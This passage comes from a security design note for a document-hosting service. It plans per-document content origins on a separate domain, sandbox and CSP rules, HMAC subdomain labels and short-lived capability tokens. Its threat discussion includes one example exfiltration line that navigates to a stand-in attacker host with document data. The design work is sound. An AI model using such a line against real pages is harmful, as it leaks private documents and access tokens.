   verification on real `slopcafe.com` + `*.slopcafe.tech`** (because
   `localhost` is a public suffix where `Domain=localhost` tests pass vacuously,
   §12): wildcard DNS (`AAAA * 100::` Proxied), proxied apex (`AAAA @ 100::`),
   Workers Route, WAF host-shape/method/path rule & rate limit, Universal SSL
   cert, Always Use HTTPS, HSTS (`includeSubDomains; preload`) on apex,
   new-zone defaults off (Email Address Obfuscation, Rocket Loader, Web
   Analytics RUM, Bot Fight Mode), **real parent-domain cookie isolation +
   cookie-bombing test** (verifying `Domain=slopcafe.tech` never reaches
   `slopcafe.com`, opportunistic `Clear-Site-Data: "cookies"` clears sub-128 KB
   cookies without wiping `localStorage`, and recording actual edge error status
   above 128 KB), Chrome 3P-cookie-blocked / Incognito `SecurityError` handling,
   and Safari framed-vs-standalone + 7-day registrable-domain storage behavior.
5. **PR 5 — Docs, runbooks & status flip** (`docs/security-model.md`,
   `docs/http-api.md`, `docs/cloudflare-setup.md`, `docs/agent-setup-runbook.md`,
   `docs/feature-roadmap.md`, `skills/publishing.md`, SOLO spec §0/§5/§7,
   `CLAUDE.md`, `README.md`, this note, `npm run build:docs`).
   *Tests:* `npm run typecheck && npm test` (`test:docs-bundle`, `test:openapi`,
   `test:lockstep`) and `npm run test:e2e`.

---

## 1. Problem & goal

Documents render today under `<iframe sandbox="allow-popups
allow-popups-to-escape-sandbox">` (`SANDBOX` in `src/serve-policy.ts`) with
**no** `allow-scripts` and **no** `allow-same-origin`, behind a strict CSP
(`RAW_CSP` in `src/serve-policy.ts`). That static tier is safe *same-origin*
only because there is no script: the sandbox gives the frame an opaque origin,
so even though the bytes come from `slopcafe.com`, there is no script to reach
`slopcafe.com`'s cookies, session, or DOM.

The moment we want **scripted documents** (issue #3, "Consider supporting
JavaScript"), two requirements collide if we stop at a single shared content
domain:

1. **Isolation from the app origin (`slopcafe.com`):** A doc with
   `allow-scripts` served from `slopcafe.com` could script the app origin if the
   sandbox were ever misconfigured or navigated directly at `/d/:id/raw` —
   reading the operator session cookie surface, calling same-origin admin
   endpoints, or scraping CSRF nonces from `/admin/console/*`. Moving content to
   a separate registrable domain (`slopcafe.tech`) puts a hard cross-site
   boundary between documents and `slopcafe.com`.
2. **Per-document client-side state (`localStorage` / `IndexedDB`):** Useful
   scripted tools — for example, a game damage calculator saving a user's gear
   loadout, a checklist, or a personal scratchpad — need to save a small amount
   of state in `localStorage` or `IndexedDB` and get it back on the next visit.
   On a *shared* flat origin (`https://slopcafe.tech`), granting
   `allow-same-origin` would put *every* document in one shared storage jar and
   one shared DOM origin; omitting `allow-same-origin` forces an opaque origin
   (`null`) where `localStorage` and `IndexedDB` throw `SecurityError` and
   cannot persist anything at all.

The fix that satisfies both requirements cleanly is **per-document origins on a
separate registrable content domain**: serve every document from its own stable
origin, **`https://<docid>.slopcafe.tech`**, derived deterministically from its
unguessable 128-bit `public_id`. Each scripted document then runs with
`sandbox="allow-scripts allow-same-origin"` (no popups in v1):

- **Isolated from `slopcafe.com`:** distinct registrable domain (`.tech` ≠
  `.com`), zero app cookies, zero app DOM access, and cannot touch
  `window.parent` / `window.frameElement` to strip its own sandbox.
- **Isolated from every other document:** `<docA>.slopcafe.tech` and
  `<docB>.slopcafe.tech` are distinct origins, so each document gets its own
  private `localStorage` and `IndexedDB` jar.
- **No outbound API calls:** under `default-src 'none'` / `connect-src 'none'` /
  `webrtc 'block'` where supported, scripts cannot `fetch`/XHR/`WebSocket` out
  (with residual channels documented in §14).

**Goal:** make stateful scripted documents possible *without* forcing them
public, *without* breaking single-domain deployments, *without* weakening the
publication boundary (issue #43) or MCP Apps safety, and *without* moving the
load-bearing CSP/sanitize wall (plane 2 in §2) somewhere a deployer can replace
it.

## 2. Scope — which plane moves (and which must not)

From issue #26's taxonomy, the codebase has three planes. This feature touches
exactly one of them, and the discipline is in **not** touching the others:

- **Plane 1 — control/data plane** (`/mcp`, `/admin/*` JSON, write/read/search/
  pack APIs, `/openapi.json`, `/healthz`, `/.well-known/*`). Stays wholly on the
  app origin (`slopcafe.com`). Untouched.
- **Plane 2 — render wall** (`/raw` bytes + CSP + sanitize). *Its browser-framed
  bytes* relocate to per-document content origins (`<docid>.slopcafe.tech`). It
  stays **authoritative and non-optional** — this is not "frontend a deployer
  can swap," it is security infrastructure that now lives on per-document
  subdomains of a second registrable domain. The *shells* (the outer chrome at
  `/`, `/d/:id`, `/s/:slug`, `/d/:id/v/:n`) stay on the app origin and point
  *at* the document's own `<docid>.slopcafe.tech` origin. Bundled platform
  documentation (`/docs`, `/docs/:name`, `/docs/:name/raw` in
  `src/platform-docs.ts`) is build-time static Markdown with no user scripting
  and stays on the app origin.
- **Plane 3 / plane-4 chrome** (consent `/authorize`, `/login`, `/logout`,
  `/admin/console/*`, `/d/:id/manage`, `/shell.js`, homepage branding). Stays on
  the app origin. Untouched.

The single most important non-goal: **the content origins must never become a
swappable/forkable surface.** They are served by the same authoritative Worker
code, reached via `*.slopcafe.tech/*`. Issue #26's "let people roll a custom
frontend" applies to plane 4 only — never to plane 2's byte path.

## 3. Decisions (locked for when this ships)

1. **One Worker, app Custom Domain + wildcard content Workers Route** — not two
   Workers (§4, §12). Origin isolation comes from the *hostname the browser
   sees*, not from separate compute.
2. **Per-document origins (`<docid>.slopcafe.tech`) are the plan of record.**
   Every document gets its own stable origin derived deterministically from its
   `public_id` (keyed one-way HMAC label recommended in Decision #3 so
   `public_id` does not leak in DNS/SNI, or reversible base32 bijection, §4.1).
   Bare `slopcafe.tech` never serves document bytes.
3. **`CONTENT_ORIGIN` is the master switch.** Unset → single-domain, static-only,
   byte-identical to today. Set → multi-origin (`<docid>.slopcafe.tech`),
   JS-eligible (§5).
4. **In multi-origin mode, the app origin emits NO browser-rendered document
   bytes (and static documents move to `<docid>.slopcafe.tech` too —
   recommended).** `<docid>.slopcafe.tech` becomes the *sole* browser iframe
   byte surface for both static and scripted docs (public, private, and
   historical versions). Static versions keep their stricter opaque-origin,
   scriptless sandbox and `RAW_CSP`; moving them at rung 2 gives one uniform
   framing path, eliminates bare-apex routing, makes static↔scripted version
   promotion seamless, and lets staging prove wildcard serving on static docs
   before scripts turn on. On `slopcafe.com`, uncredentialed and
   cookie-authenticated requests to `/d/:id/raw` and `/d/:id/v/:n/raw` return
   opaque `404` so a browser can never navigate directly to executable document
   HTML on the app origin. Programmatic **Bearer-authenticated** byte/API
   surfaces (`/text`, `/source`, `/links`, MCP, and `Authorization: Bearer`
   reads of `/d/:id`, `/s/:slug`, `/d/:id/raw`, `/d/:id/v/:n/raw` used by
   headless scripts and `CORS_ALLOWED_ORIGINS` web clients) stay on
   `slopcafe.com` — Bearer headers are never ambient in a browser navigation,
   and those responses keep non-executable headers (never relaxing `RAW_CSP` on
   `slopcafe.com`, and adding bare CSP `sandbox` — opaque origin, zero flags —
   plus `X-Script-Profile` on app-origin Bearer `/raw`, `/d/:id`, and `/s/:slug`
   byte responses, §11.2).
5. **Private docs and historical versions render on `<docid>.slopcafe.tech` via
   a short-lived capability token** minted by the app-origin shell after its
   authorization check passes (§6). This keeps "private + scripted" possible
   across the cookie boundary and preserves operator-only historical versions
   even for public documents.
6. **Scripted versions use `sandbox="allow-scripts allow-same-origin"` (still no
   popups in v1), enforced in BOTH the iframe attribute and HTTP CSP
   `sandbox`.** The script profile lives per version on `versions` (like
   `source_format`), and sandbox + `RAW_CSP` are derived from the **served
   version's** profile (§8–§9). Static versions keep `sandbox="allow-popups
   allow-popups-to-escape-sandbox"` (opaque origin, scriptless) even on
   `<docid>.slopcafe.tech`.
7. **The token substitutes for the principal/visibility check only** — never for
   the host-to-path binding (`hostPublicId === pathId`), the existence/revoked
   gate, or the publication boundary, all of which the content branch still
   enforces (§4, §6, §14). A leaked token cannot cross documents, cannot outlive
   a revoke, and a live-doc token cannot reach an unpromoted version.

## 4. Topology, DNS-safe `<docid>` encoding & host dispatch

### 4.1 Mapping `public_id` to a DNS-safe `<docid>` subdomain label

Slopcafe's `public_id` (`src/ids.ts`, `PUBLIC_ID_RE = /^[A-Za-z0-9_-]{22}$/`) is
22 characters of **case-sensitive URL-safe base64** encoding 16 CSPRNG bytes
(128 bits). Raw `public_id` **cannot** be dropped verbatim into
`<public_id>.slopcafe.tech`:

- **DNS hostnames and browser `Origin` serialization are case-insensitive**
  (lowercased automatically), which collapses uppercase/lowercase base64url
  characters and breaks case-sensitive D1 lookups on `documents.public_id`.
- **Underscore (`_`) and leading/trailing hyphens (`-`) are illegal in RFC 1123
  hostname labels** and rejected by CA/Browser Forum wildcard TLS rules
  (`*.slopcafe.tech`) and browser URL stacks. Existing production documents
  already hold `public_id`s containing uppercase letters, `_`, and `-`.

To support every existing and future document with **zero D1 schema migration**,
`src/content-origin.ts` maps `public_id` to a single lowercase RFC 4648 base32
label (`[a-z2-7]`). Because moving a **reversible** encoding into the subdomain
exposes `public_id` in cleartext DNS resolver logs and non-ECH TLS ClientHello
SNI — and for an unlisted public document `public_id` *is* the entire read
capability (§14) — there are two concrete encodings (Decision #3):

- **Option A — Keyed one-way HMAC label (recommended):**
  Compute `docOriginLabel(publicId, labelKey) =
  base32Lower(HMAC-SHA256(labelKey, publicId).slice(0, 16))` (128 bits → 26
  lowercase RFC 4648 base32 characters, strictly `/^[a-z2-7]{26}$/`, with 2
  trailing zero pad bits).
  - **Why no inversion is needed:** Both `/d/:id/raw` and `/d/:id/v/:n/raw`
    already carry `:id` in the path, so `contentHandler` never needs to decode
    the host label back to `public_id` — it computes `docOriginLabel(pathId,
    labelKey)` forward and verifies `timingSafeEqual(hostLabel, expected)`
    **before touching D1**.
  - **Properties:** Zero `public_id` recovery from DNS/SNI logs (protects
    unlisted public capability URLs); 128-bit collision resistance (~2^64
    birthday bound); zero D1 schema migration; strictly lowercase `[a-z2-7]`
    (100% RFC 1123 & wildcard TLS valid).
  - **Operational constraint:** `ORIGIN_LABEL_KEY` must be a **dedicated
    permanent secret** (distinct from `HMAC_PEPPER` and `OPERATOR_TOKEN` so
    rotating auth/cap secrets never shifts origins) and **must never be rotated
    or lost**, or every document's origin changes and all saved
    `localStorage`/`IndexedDB` state is orphaned.
- **Option B — Stateless reversible base32 bijection (alternative):**
  - **Encoding (`encodeDocOriginLabel(publicId)`):** map each of the 22
    base64url characters (`[A-Za-z0-9_-]`) to its 6-bit value (22 × 6 = 132
    bits) and pack those 132 bits into **27 lowercase RFC 4648 base32
    characters** (`ceil(132 / 5) = 27`, strictly `/^[a-z2-7]{27}$/`, with the 3
    trailing unused bits forced to `0`).
  - **Decoding (`decodeDocOriginLabel(label)`):** validate `/^[a-z2-7]{27}$/`,
    require the 3 trailing bits to be `0` (rejecting non-canonical labels), and
    unpack back to the exact case-sensitive 22-char `public_id`.
  - **Properties:** Total 1-to-1 bijection over the entire `PUBLIC_ID_RE` domain
    (132 bits into 27 chars with 3 zero pad bits), zero extra secret to back up
    or preserve, O(1) pure string math — **trade-off:** anyone observing DNS or
    non-ECH SNI can invert `<docid>` back to `public_id` (§14).

Under either option, `<docid>` is strictly lowercase `[a-z2-7]` (well under
DNS's 63-char label limit: no uppercase, no `_`, no `-`, never `xn--` Punycode),
100% valid under RFC 1123 and Cloudflare's first-level wildcard Universal SSL
(`*.slopcafe.tech`), and **stable for the lifetime of the document** across all
versions. Throughout this note, `<docid>.slopcafe.tech` is shorthand for
`<docOriginLabel(public_id)>.slopcafe.tech` (or `<encodeDocOriginLabel(public_id)>.slopcafe.tech`
under Option B).

### 4.2 Wrapper-stack placement & fail-closed host dispatch

`src/index.ts` exports a four-wrapper stack around `innerHandler`:

```ts
export default withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler))));
```

Because `wrapWithOAuth` (`@cloudflare/workers-oauth-provider`) intercepts
`/mcp`, `/token`, `/register`, `/.well-known/oauth-authorization-server`, and
`/.well-known/oauth-protected-resource` **before** `innerHandler` runs — and
`withCors` answers `OPTIONS` preflights inside it — host dispatch **must** sit
**outside `wrapWithOAuth` and `withCors`** (e.g.,
`withContentOrigin(withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler)))))`),
with `withHeadSupport` wrapping the content branch so `HEAD /d/:id/raw` keeps
working.

In multi-origin mode (`CONTENT_ORIGIN` set), `withContentOrigin` normalizes
`new URL(req.url).host` (**lowercase-then-match**, with default port stripped;
rejecting trailing dots or malformed hosts) and dispatches **strictly**:

1. **Exact match on `APP_ORIGIN` host** (e.g., `slopcafe.com`) → app stack
   (`withAudit → wrapWithOAuth → withCors → withHeadSupport → innerHandler`).
2. **Strict `<docid>.<content-host>` match** (single lowercase label matching
   `/^[a-z2-7]{26}$/` under Option A HMAC, or `/^[a-z2-7]{27}$/` with canonical
   `decodeDocOriginLabel` under Option B base32, followed by `.${contentHost}`
   with matching port) → `withHeadSupport → contentHandler(req, env, ctx,
   hostLabel)`.
   - **Mandatory host-to-path binding:** On `GET/HEAD /d/:id/raw` and
     `GET/HEAD /d/:id/v/:n/raw`, `contentHandler` checks
     `timingSafeEqual(hostLabel, docOriginLabel(id, labelKey))` (or
     `id === hostPublicId` under Option B) **before touching D1** and returns
     opaque `404` on any mismatch. Document A's origin (`<docA>.slopcafe.tech`)
     can **never** serve Document B's bytes (`/d/<docB>/raw`), eliminating
     cross-document origin confusion structurally.
   - **Service-Worker & MIME-type defense-in-depth:** `contentHandler`
     immediately returns opaque `404` for any request carrying a
     `Service-Worker` request header, and content hosts **never** emit a
     JavaScript MIME type (`text/html; charset=utf-8` + `nosniff` only, §8).
   - **Opportunistic cookie self-healing:** Whenever a request reaching
     `contentHandler` carries a non-empty `Cookie` header (below Cloudflare's
     128 KB edge header limit), emit `Clear-Site-Data: "cookies"` on the
     response to clear stray `slopcafe.tech` cookies without touching
     `localStorage`/`IndexedDB` (§11.1).
   - **Framed-only gate for private scripted docs (per Decision #2):** If
     Decision #2 Option A is chosen, `contentHandler` rejects private scripted
     `/raw` requests whose `Sec-Fetch-Dest` header is not `"iframe"` with
     opaque `404` (§8, §14).
3. **Everything else → opaque `404` (fail closed):**
   - **Bare `slopcafe.tech`** (the content parent apex) → opaque `404` over
     HTTPS (or optional HTTPS `302` → `https://slopcafe.com` with the HSTS
     header for preload eligibility, Decision #4 & §12; never serves documents
     or APIs).
   - Multi-level subdomains (`a.b.slopcafe.tech`), `www.slopcafe.tech`,
     non-canonical/invalid labels (`foo.slopcafe.tech`), `*.workers.dev`,
     preview URLs, stray CNAMEs, or trailing-dot hosts → opaque `404`.
   *(Note: these routes describe the Worker layer; Cloudflare's edge still
   serves its built-in `/cdn-cgi/*` endpoints on every proxied host outside the
   Worker — see §12.)*

```
   slopcafe.com            ────► ┌─ one Worker, one set of bindings ──────────────────┐
   (app origin, exact)           │  withContentOrigin (outermost, fail-closed)        │
                                 │    host === APP_ORIGIN host                        │
                                 │      → withAudit → wrapWithOAuth → withCors →      │
                                 │        withHeadSupport → innerHandler              │
                                 │        (planes 1, 3, 4 + plane-2 shells framing    │
                                 │         <docid>.slopcafe.tech + Bearer-only API)   │
                                 │                                                    │
   <docid>.slopcafe.tech   ────► │    host matches strict ^([a-z2-7]{26|27})\.slopcafe.tech$ │
   (per-document origin)         │      (lowercase-then-match → hostLabel)            │
                                 │      → withHeadSupport → contentHandler            │
                                 │        ONLY (Worker layer; CF owns /cdn-cgi/*):    │
                                 │          GET/HEAD /d/:id/raw      (label===f(id))  │
                                 │          GET/HEAD /d/:id/v/:n/raw (label===f(id))  │
                                 │          GET /s/*, /docs, /docs/*,                 │
                                 │              /d/* (not ending in /raw) → 302 APP   │
                                 │        reject Service-Worker header (404),         │
                                 │        anonymous, no Set-Cookie, no OAuth/CORS,    │
                                 │        Clear-Site-Data: "cookies" if Cookie seen,  │
                                 │        explicit worker-src 'none' + CSP sandbox,   │
                                 │        opaque 404 for everything else              │
                                 │                                                    │
   bare slopcafe.tech,     ────► │    anything else (bare apex unless redirected,     │
   a.b.slopcafe.tech,            │      *.workers.dev, preview URLs, invalid labels)  │
   other Host                    │      → opaque 404 (fail closed)                    │
                                 └────────────────────────────────────────────────────┘
                                             │                    │
                                        D1 (META)             R2 (DOCS)
```

*(When `CONTENT_ORIGIN` is unset, `withContentOrigin` is a zero-cost pass-through
to the existing single-domain stack.)*

**Why syntactic redirects on `<docid>.slopcafe.tech` for `/s/*`, `/docs*`, and
non-`/raw` `/d/*`:** Sanitizer v1.6/v1.7 injects `target="_blank" rel="noopener
noreferrer"` on relative on-platform links (`href="/s/…"`, `href="/d/…"`,
`href="/docs…"`). When document bytes are served from
`https://<docid>.slopcafe.tech/d/:id/raw`, the browser resolves those relative
hrefs against `https://<docid>.slopcafe.tech`. Without routing them back to
`APP_ORIGIN`, every cross-document link in the corpus would 404 — including
links to `/d/<other>/v/<n>`, `/d/<other>/manage`, and `/d/<other>/text`. A
purely syntactic `302` redirect on `<docid>.slopcafe.tech` for `/s/<rest>`,
`/docs` / `/docs/<rest>`, and **any `/d/*` path not ending in `/raw` (or
`/raw/`)** → `${APP_ORIGIN}${pathname}${search}` touches no DB, creates no
existence oracle, preserves `Referrer-Policy: no-referrer`, and keeps stored R2
bytes completely origin-agnostic (preserving single-domain mode and backup
portability). Path validation must ensure the resolved `Location` target can
never leave `APP_ORIGIN` (rejecting leading `//`, backslashes `\`, or any URL
whose `.origin !== APP_ORIGIN` with opaque `404`). In-frame, the shell's exact
`frame-src https://<docid>.slopcafe.tech` blocks the `302` from loading
`slopcafe.com` inside the iframe, while clicked `target="_blank"` anchors on
static docs open normally in a new tab on `slopcafe.com`.

**Why one Worker, not two.** Serving a `/raw` requires a D1 lookup (resolve
`public_id` → `revoked_at` / `visibility` / `published_ver` / `current_ver` →
R2 key + `source_format` + per-version script profile) and an R2 GET. A "thin
proxy" content Worker would still need both bindings — it is not thin. A second
Worker buys *code* blast-radius isolation but **zero** extra *origin* isolation
— that is already won by `<docid>.slopcafe.tech`. Start with one Worker; revisit
only if the threat model later demands code isolation.

## 5. Configuration — the switch and the ladder

Four `[vars]`, following the `DEFAULT_DOCUMENT_VISIBILITY` / `SESSION_EPOCH` /
`CORS_ALLOWED_ORIGINS` / `HOMEPAGE_PUBLIC_ID` single-reader discipline
(non-secret config in gitignored `wrangler.toml`, documented in tracked
`wrangler.toml.example`, declared in `src/env.ts`, and read exclusively through
normalizing helpers in `src/content-origin.ts`):

```toml
[vars]
APP_ORIGIN             = "https://slopcafe.com"   # exact app origin for frame-ancestors & link redirects
CONTENT_ORIGIN         = "https://slopcafe.tech"  # UNSET = single-domain mode; SET = base origin for <docid>.<host>
ALLOW_DOCUMENT_SCRIPTS = "false"                  # JS opt-in; only honorable when CONTENT_ORIGIN is set
CAP_EPOCH              = "1"                      # rotation counter for content capability tokens (default "1")
```

`CONTENT_ORIGIN` carries the **base content origin** (scheme + registrable
parent domain + optional local-dev port); per-document origins are constructed
by prepending `<encodeDocOriginLabel(publicId)>.` to its host (e.g.,
`https://slopcafe.tech` → `https://<docid>.slopcafe.tech`, and in local dev
`http://localhost:8787` → `http://<docid>.localhost:8787`). Origins are parsed
through the same strict canonicalization rules as `normalizeOrigin` in
`src/cors.ts` (scheme + host + optional port; no path, query, fragment,
userinfo, or wildcard). In addition:

- `CONTENT_ORIGIN` and `APP_ORIGIN` must be **distinct origins** — and for
  production non-loopback hosts, distinct registrable domains over `https:` (so
  `<docid>.<content-host>` can never be same-site with `APP_ORIGIN`, nor a
  subdomain of `APP_ORIGIN`). Reject IP-literal `CONTENT_ORIGIN` (cannot take a
  subdomain label; use `http://localhost:8787` in local dev, §12). If
  `CONTENT_ORIGIN` is set without a valid `APP_ORIGIN`, or violates these rules,
  fail closed and log (same discipline as `cors.bad_origin` /
  `HOMEPAGE_PUBLIC_ID`).
- Never allow `http:` for non-loopback `CONTENT_ORIGIN` or `APP_ORIGIN` (plain
  `http://127.0.0.1:…` / `http://localhost:…` stays permitted for `wrangler dev`).

The config **ladder** — each rung gated on the one below, so misconfiguration
fails safe:

1. **`CONTENT_ORIGIN` unset → single-domain, static-only.** Byte-serving is
   same-origin `/d/:id/raw`, shell CSP `frame-src 'self'`, raw CSP
   `frame-ancestors 'self'`, scripts off. Unchanged from today.
   `ALLOW_DOCUMENT_SCRIPTS` is **inert** here — a single-domain deploy *cannot*
   enable scripts (there is no isolated per-document origin to run them on),
   and the code must refuse to honor it.
2. **`CONTENT_ORIGIN` set (with valid, distinct `APP_ORIGIN`) → multi-origin
   per-document serving, static-only.** All browser-framed doc bytes serve from
   `https://<docid>.slopcafe.tech/d/:id/raw`; private docs and historical
   versions carry a capability token. Still static (opaque-origin, scriptless)
   unless rung 3.
3. **`ALLOW_DOCUMENT_SCRIPTS=true` (requires rung 2) → scripts eligible.**
   The served version's per-version script profile (`versions.script_profile`)
   decides which versions receive `sandbox="allow-scripts allow-same-origin"`
   and scripted `RAW_CSP` (§8–§9).

`APP_ORIGIN` is explicit (not derived from the request) because the content
branch must name it *exactly* in `frame-ancestors` (§8) and in syntactic
redirects (§4), while the content request's own `Host` is
`<docid>.slopcafe.tech`, not `slopcafe.com`.

## 6. The content-origin capability token (the private & history bridge)

This is the mechanism that makes constraint #2 (no forced-public) and operator
version-history viewing hold across the cross-site boundary. Every
`<docid>.slopcafe.tech` origin is on a different registrable domain from
`slopcafe.com`, so the operator's host-only `SameSite=Lax` `awh_session` cookie
**structurally cannot reach it** — the content origin's principal is *always
anonymous by construction*. For live public docs that is exactly right. For
**private docs** and for **operator historical-version views** (`/d/:id/v/:n/raw`,
which `src/serve.ts` gates as operator-only for *both* public and private
documents), we authorize the read without the cookie following via a
**short-lived signed capability token**.

**Minted** by the app-origin **shell** handlers (`serveShell` / `serveBySlug`
for private live docs after `canRead` passes; `serveVersionShell` for *every*
historical version — public or private — after `authenticateOperatorRequest`
passes):

```
payload = base64url(JSON{ pv: 1, s: "live" | "version", d: public_id, v: version_no, exp: nowMs + TTL })
token   = payload + "." + hmacSha256Hex(payload, capSigningKey)
```

- **Pure crypto core (`src/content-cap.ts`)** following `src/session.ts`'s exact
  discipline: reuses `hmacSha256Hex` and `timingSafeEqual` from `src/auth.ts`,
  takes explicit `nowMs` / `pepper` / `epoch`, validates the hex signature
  shape/length (`/^[0-9a-f]{64}$/`) **before** `timingSafeEqual` (bounding work
  since `timingSafeEqual` loops `max(len(a), len(b))` and HMAC-SHA256 hex
  length is public), checks the signature **before** `JSON.parse`, validates
  `pv === 1`, exact string `d` (`typeof o.d === "string" && o.d === expectedId`),
  `v` as a safe integer `>= 1` (`typeof o.v === "number" &&
  Number.isSafeInteger(o.v) && o.v >= 1`), and finite `exp > nowMs`, and
  **fails closed** (refuses to mint / returns `null` on verify) if
  `HMAC_PEPPER` is unset or empty.
- **`capSigningKey`** derives from `HMAC_PEPPER`, **not** `OPERATOR_TOKEN`:
  `hmacSha256Hex("awh-content-cap/v" + CAP_EPOCH, HMAC_PEPPER)`. `CAP_EPOCH`
  (default `"1"`) is the cheap "invalidate all outstanding caps" knob; rotating
  `HMAC_PEPPER` also invalidates them. Never log the token in application logs
  or `audit_events`. *(Note: Cloudflare Workers Logs (`[observability]`)
  automatically record request URLs including `?t=` query strings inside the
  operator's account — see §14.)*
- **TTL** short (~5 min). The iframe loads once on shell render, so a short life
  is ample; a stale token just means reloading the top-level shell on
  `slopcafe.com`, which re-mints — and lands on the **same `<docid>.slopcafe.tech`
  origin**, so any saved `localStorage`/`IndexedDB` state is preserved across
  token refreshes.
- **Triple binding (`hostLabel === expectedLabel(pathId)` and `pathId === token.d`)
  + explicit scope (`s`) + exact version (`v`).** Separating `"live"` from
  `"version"` guarantees a live-doc token cannot be replayed against
  `/d/:id/v/:n/raw` and a historical-version token cannot be replayed against
  `/d/:id/raw`; binding the host label to `pathId` and `token.d` guarantees a
  token minted for Document A can never be redeemed on Document B's origin.

**Verified** on the content branch (`<docid>.slopcafe.tech`), in strict
no-oracle order:

- **`GET /d/:id/raw` (live document):**
  1. Reject any `Service-Worker` header; validate `PUBLIC_ID_RE` and enforce
     **host-to-path binding** (`hostLabel === docOriginLabel(id, labelKey)`
     under Option A, or `id === hostPublicId` under Option B). Any mismatch →
     opaque `404` before D1.
  2. Run the D1 lookup using `SERVED_VER_SQL` (`src/served-version.ts`, issue
     #43). Missing row or `revoked_at` set → opaque `404`. *(The token never
     bypasses this — revoke kills a leaked token instantly.)*
  3. `visibility === "public"` → serve the promoted `published_ver` bytes
     resolved by `SERVED_VER_SQL`, **no token required** (any `?t=` is ignored,
     so a token can never override the publication boundary on a public doc).
  4. `visibility === "private"` → require `?t=`. Check 64-char hex sig shape,
     constant-time-verify the HMAC, check `pv === 1`, `s === "live"`,
     `exp > now`, exact string `d === id`, and safe integer `v >= 1`, then look
     up and serve **exact** version `v` (`version_no = v` on `d` with
     `d.revoked_at IS NULL`); if the served version is scripted and Decision #2
     Option A (framed-only for private scripted docs) is enabled, also require
     `Sec-Fetch-Dest === "iframe"`. Any failure → the **same opaque `404`** a
     missing/private-to-anonymous doc gives. **Never `401`, no existence
     oracle.**
  5. **After** the gate passes, check `If-None-Match` (`ifNoneMatchSatisfied` in
     `src/conditional.ts`) → `304` if matched (preserving no-oracle ordering),
     then stream from R2 (prepending `READER_THEME_PREFIX` for
     `source_format === "markdown"`). Never emit `x-doc-current-version` on the
     content branch (it is a credentialed writer preflight header only).

- **`GET /d/:id/v/:n/raw` (operator historical version — public OR private):**
  1. Reject any `Service-Worker` header; validate `PUBLIC_ID_RE`, enforce
     **host-to-path binding** (`hostLabel === docOriginLabel(id, labelKey)` or
     `id === hostPublicId`), and validate positive integer `n`.
  2. Require `?t=`. Check 64-char hex sig shape, verify HMAC, `pv === 1`,
     `s === "version"`, `exp > now`, exact string `d === id`, and safe integer
     `v === n`. Any failure → opaque `404`. *(Always required — even when
     `doc.visibility === "public"` — because historical and unpromoted versions
     of public documents are operator-only under issue #43.)*
  3. D1 lookup for `(public_id, version_no = n)` with `d.revoked_at IS NULL`.
     Missing or revoked → opaque `404`.
  4. `If-None-Match` → `304` check, then stream from R2 (with Markdown theme
     prefix if `source_format === "markdown"`).

**Private scripted documents & top-level navigation (Decision #2):**
Because a top-level scripted document has no parent shell `frame-src` to block
self-navigation (`location = "https://evil.example/?d=…"`), opening a **private**
scripted document top-level lets a single line of script exfiltrate its body,
typed input, and `?t=` token and land the tab on a phishing page (§8, §14).
**Decision #2 recommends enforcing framed-only for private scripted documents**
(requiring `Sec-Fetch-Dest: iframe` on private scripted `/raw`), keeping
top-level standalone access for public docs (and static docs). If Kyle instead
chooses Decision #2's alternative (allowing top-level standalone for private
scripted docs to preserve Safari cross-restart storage), then reloading an
expired ~5 min `?t=` tab returns `404` and re-opening via `slopcafe.com/d/:id`
re-mints `?t=` onto the same `<docid>.slopcafe.tech` origin (note also that
top-level `?t=` URLs appear in browser history for their ~5 min TTL).

What the token does **not** grant: no write, no operator authority, no
cross-document access, no bypass of existence/`revoked_at`, and no bypass of
`published_ver` on public docs. It is strictly a time-boxed read capability for
one doc-version's bytes on that document's own origin.

## 7. Render flow, end to end

Multi-origin mode, operator viewing a **private** scripted doc (e.g., a game
damage calculator):

1. Browser → `GET https://slopcafe.com/d/:id` (top-level shell, app origin).
   Operator's `awh_session` cookie present → `authenticateOperatorRequest` →
   operator.
2. `canRead(operator, doc)` → true. Shell handler computes the document's stable
   origin `https://<docid>.slopcafe.tech` (`encodeDocOriginLabel(public_id)`)
   and mints a `"live"` capability token (§6) because `doc.visibility ===
   "private"`, pinned to `servedVersion(row)`.
3. Shell HTML returned with
   `<iframe sandbox="allow-scripts allow-same-origin" src="https://<docid>.slopcafe.tech/d/:id/raw?t=<token>" referrerpolicy="no-referrer">`,
   `SHELL_CSP` allowing **exact** `frame-src https://<docid>.slopcafe.tech`
   (§8), `Cross-Origin-Opener-Policy: same-origin`, and a visible "Scripted
   document" marker in the shell chrome. Sandbox flags are derived from the
   **served version's** script profile (`allow-scripts allow-same-origin` when
   rung 3 is on and that version's profile is scripted; static `SANDBOX`
   otherwise — §9).
4. Browser loads the iframe → `GET https://<docid>.slopcafe.tech/d/:id/raw?t=…`
   (per-document content origin; **no app cookie** flows here).
   `withContentOrigin` matches the strict `<docid>.slopcafe.tech` pattern,
   decodes `hostPublicId`, and dispatches to `contentHandler` (bypassing
   OAuth/CORS). Handler checks `id === hostPublicId`, verifies revoke + token
   (§6), reads the served version's script profile, and serves the bytes with
   `frame-ancestors https://slopcafe.com`, `COMMON_HEADERS`, and the matching
   `RAW_CSP` including the HTTP CSP `sandbox` directive (`sandbox allow-scripts
   allow-same-origin` for scripted; `sandbox allow-popups
   allow-popups-to-escape-sandbox` for static).
5. The scripted version runs in its **own unique origin**
   `https://<docid>.slopcafe.tech` (enforced by both the iframe `sandbox`
   attribute and the HTTP CSP `sandbox` header): it can save and read state in
   its own `localStorage` and `IndexedDB`, has **no** app cookies, **no** app
   DOM access (cannot touch `window.parent` / `window.frameElement`), **no**
   other document's storage or DOM, **no** `fetch`/XHR/`WebSocket` under
   `connect-src 'none'` (plus `webrtc 'block'` where supported), and **no**
   popups, modals, or form submissions in v1.
6. On a **static** version rendered from `https://<docid>.slopcafe.tech`, if the
   user clicks a cross-document link `<a href="/s/other-doc">` (or
   `/d/<other>/manage`, `/d/<other>/v/<n>`, `/docs/…`, tagged `target="_blank"
   rel="noopener noreferrer"` by sanitizer v1.6/v1.7), the new tab hits
   `https://<docid>.slopcafe.tech/s/other-doc`, receives a syntactic `302` to
   `https://slopcafe.com/s/other-doc`, and opens normally on the app origin.
   (On a **scripted** version in v1, `allow-popups` is off by design; see §9.)

The other three app-origin shells behave symmetrically:

- **Public `/d/:id` and `/s/:slug`:** identical minus step 2's mint and `?t=`
  (tokenless `https://<docid>.slopcafe.tech/d/:id/raw`, serving `published_ver`,
